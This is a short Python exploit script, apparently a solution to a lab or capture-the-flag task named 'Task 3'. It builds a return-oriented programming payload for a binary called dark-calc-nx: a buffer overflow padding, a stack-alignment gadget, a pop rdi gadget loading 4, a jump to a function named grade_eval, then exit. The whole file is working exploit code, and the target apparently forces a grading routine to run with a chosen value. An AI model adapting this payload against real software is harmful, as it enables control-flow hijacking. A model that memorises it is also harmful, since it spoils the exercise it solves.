#!/usr/bin/env python3
"""Task 3: ROP on dark-calc-nx -> grade_eval(4)."""
import struct
import sys

p64 = lambda x: struct.pack("<Q", x)

payload  = b"A" * 0x18
payload += p64(0x401A34)   # ret (stack alignment for printf)
payload += p64(0x401A33)   # pop rdi; ret
payload += p64(4)          # rdi = 4
payload += p64(0x401978)   # grade_eval
payload += p64(0x4016E0)   # exit@plt
payload += b"\n"

sys.stdout.buffer.write(payload)
